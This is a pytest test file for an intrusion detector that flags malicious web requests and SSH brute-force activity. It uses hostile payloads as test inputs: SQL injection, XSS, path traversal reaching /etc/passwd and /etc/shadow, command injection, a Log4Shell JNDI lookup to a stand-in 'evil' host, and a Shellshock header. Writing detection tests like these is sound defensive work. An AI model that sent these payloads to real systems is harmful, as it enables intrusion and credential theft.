from urllib.parse import quote_plus

import pytest

from threatmapx.detector import INCIDENT_GAP, Detector, Limits
from threatmapx.explain import explain, outcome
from threatmapx.model import RequestModel, inputs
from threatmapx.normalize import canonical, decode
from threatmapx.parsers import HttpRequest, SshEvent
from threatmapx.rules import match

IP = "45.155.0.9"
MODEL = RequestModel()


def categories(target, agent="", referer=""):
    return {m.rule.category for m in match(canonical(decode(target)), agent.lower(), referer.lower())}


@pytest.mark.parametrize("target, expected", [
    ("/item?id=1%27%20OR%20%271%27=%271", "sqli"),
    ("/item?id=1;DROP TABLE users", "sqli"),
    ("/item?id=1 AND SLEEP(5)", "sqli"),
    ("/item?id=1 /*!50000UnIoN*/ /*!50000SeLeCt*/ 1,2", "sqli"),
    ("/s?q=<script>alert(1)</script>", "xss"),
    ("/s?q=\"><img src=x onerror=alert(1)>", "xss"),
    ("/get?file=../../../../etc/passwd", "path_traversal"),
    ("/static/..%252f..%252f..%252fetc/shadow", "path_traversal"),
    ("/cgi-bin/%c0%ae%c0%ae/%c0%ae%c0%ae/bin/sh", "path_traversal"),
    ("/?page=php://filter/convert.base64-encode/resource=index", "path_traversal"),
    ("/ping?host=127.0.0.1;cat /etc/passwd", "command_injection"),
    ("/ping?host=127.0.0.1%0Awhoami", "command_injection"),
    ("/?x=${jndi:ldap://evil/a}", "command_injection"),
    ("/?a=1%0d%0aSet-Cookie:%20admin=1", "command_injection"),
    ("/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input", "command_injection"),
    ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "known_exploit"),
    ("/.env", "sensitive_file"), ("/app/.git/config", "sensitive_file"), ("/backup.sql.gz", "sensitive_file"),
    ("/wp-login.php", "recon"),
])
def test_attacks_are_recognised(target, expected):
    assert expected in categories(target)


@pytest.mark.parametrize("target", [
    "/", "/blog/union-square-select-committee", "/search?q=select+a+plan+from+the+menu", "/search?q=O'Brien+and+sons",
    "/search?q=rock+%26+roll", "/drop-table-decor", "/articles/how-to-use-script-tags", "/?utm_source=news&utm_medium=email",
    "/login?next=/account/settings", "/login?next=https%3A%2F%2Fexample.com%2Fcart", "/c++/tutorial?page=2", "/files/v1..v2.diff",
    "/product/50%25-off", "/api/items?sort=-price&limit=10&offset=20", "/environment", "/search?q=cat+food", "/tag/echo",
    "/?q=5+or+6+people", "/?callback=jQuery1123&_=1700000000", "/img/a.b...c.png", "/search?q=price+%3C+100", "/.well-known/acme-challenge/x",
])
def test_ordinary_requests_are_left_alone(target):
    assert categories(target, "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/126.0", "https://example.com/?q=1") == set()


def test_attack_in_a_header():
    assert "command_injection" in categories("/", agent="${jndi:ldap://x/a}")
    assert "command_injection" in categories("/", referer="() { :; }; /bin/bash -c id")
    assert "scanner" in categories("/", agent="sqlmap/1.8")


def test_patterns_stay_fast_on_hostile_input():
    import time
    start = time.perf_counter()
    for text in ("a" * 8000, "<" * 8000, "../" * 2700, "(select " * 1000, "'or" * 2700, "${" * 4000, "= " * 4000, "case when " * 800, "\n" * 8000):
        match(canonical(decode("/?q=" + text)), text, text)
    assert time.perf_counter() - start < 2


# ── Model ──
def test_model_reads_values_not_paths_or_names():
    assert inputs("/scripts/admin/backup?page=7&sort=desc") == []
    assert inputs("/x?name=hello%20wonderful%20world") == ["hello wonderful world"]
    assert MODEL.score("/scripts/index?page=4")[0] == 0.0


@pytest.mark.parametrize("text", ["what's new?", "women's shoes size 7", "cotton & silk", "is it \"organic\"?", "price < 500; free delivery"])
def test_model_leaves_ordinary_searches_alone(text):
    assert MODEL.score("/search?q=" + quote_plus(text))[0] < MODEL.threshold


def test_explanation_adds_up_to_the_score():
    import math
    view = MODEL.explain("1' and extractvalue(1,concat(0x7e,version()))-- -")
    assert view["score"] > MODEL.threshold
    assert 1 / (1 + math.exp(-(view["bias"] + sum(view["heat"])))) == pytest.approx(view["score"], abs=0.01)


# ── Behaviour over time ──
def request(target="/", ts=0.0, status=200, size=1000, method="GET", ip=IP):
    return HttpRequest(ts, ip, method, target, status, size, "", "Mozilla/5.0")


def failed(ts, user="root", ip=IP, pid=None, kind="failed", method="password"):
    return SshEvent(ts, ip, user, kind, int(ts * 10) if pid is None else pid, 1, method)


def feed(detector, events):
    found = {}
    for e in events:
        for incident in detector.web(e) if isinstance(e, HttpRequest) else detector.ssh(e):
            found[id(incident)] = incident
    return list(found.values())


def test_four_wrong_passwords_are_a_person_five_are_an_attack():
    assert feed(Detector(1), [failed(i) for i in range(4)]) == []
    (incident,) = feed(Detector(1), [failed(i) for i in range(5)])
    assert incident.category == "ssh_bruteforce" and incident.count == 5


def test_slow_guessing_is_still_found():
    (incident,) = feed(Detector(1), [failed(i * 1200) for i in range(20)])
    assert incident.count == 20


def test_one_failed_login_logs_several_lines_but_counts_once():
    events = []
    for i in range(6):
        events += [failed(i, pid=i, kind="weak"), failed(i, pid=i)]
    (incident,) = feed(Detector(1), events)
    assert incident.count == 6


def test_login_after_guessing_is_critical():
    found = feed(Detector(1), [*[failed(i) for i in range(8)], failed(9, "deploy", kind="accepted")])
    incident = next(i for i in found if i.category == "ssh_login_after_guessing")
    assert incident.level == "critical" and outcome(incident)[0] == "succeeded"
    assert "deploy" in explain(incident, "India")["summary"]
    guessing = next(i for i in found if i.category == "ssh_bruteforce")
    assert "worked" in outcome(guessing)[1]


def test_login_with_a_key_after_failures_is_not_reported():
    found = feed(Detector(1), [*[failed(i) for i in range(8)], failed(9, kind="accepted", method="publickey")])
    assert {i.category for i in found} == {"ssh_bruteforce"}


def test_missing_pages():
    scan = [request(f"/p{i}", i, 404) for i in range(25)]
    (incident,) = feed(Detector(1), scan)
    assert incident.category == "content_scan" and incident.count == 25
    # One broken image requested many times, or a visitor who mostly gets real pages, is not a scan.
    assert feed(Detector(1), [request("/gone.png", i, 404) for i in range(100)]) == []
    assert feed(Detector(1), [r for i in range(25) for r in (request("/a", i), request("/b", i), request(f"/p{i}", i, 404))]) == []


def test_flood_limit():
    assert feed(Detector(1), [request("/", i / 29) for i in range(1000)]) == []
    (incident,) = feed(Detector(1), [request("/", i / 60) for i in range(1000)])
    assert incident.category == "http_flood" and incident.count == 1000


def test_web_login_guessing():
    (incident,) = feed(Detector(1), [request("/user/login", i, method="POST") for i in range(12)])
    assert incident.category == "web_bruteforce" and incident.count == 12


def test_served_secret_file_is_critical_but_a_catch_all_page_is_not():
    (incident,) = feed(Detector(1), [request("/.env", 1, 200, 812)])
    assert incident.level == "critical" and "leaked" in outcome(incident)[1]
    (incident,) = feed(Detector(1), [request("/", 0, 200, 5000), request("/.env", 1, 200, 5000)])
    assert incident.level == "medium"


def test_quiet_period_starts_a_new_incident():
    assert len(feed(Detector(1), [request("/.env", 0, 404), request("/.env", INCIDENT_GAP, 404)])) == 1
    assert len(feed(Detector(1), [request("/.env", 0, 404), request("/.env", INCIDENT_GAP + 1, 404)])) == 2


def test_limits_can_be_changed():
    assert len(feed(Detector(1, limits=Limits(ssh_failures=2)), [failed(0), failed(1)])) == 1
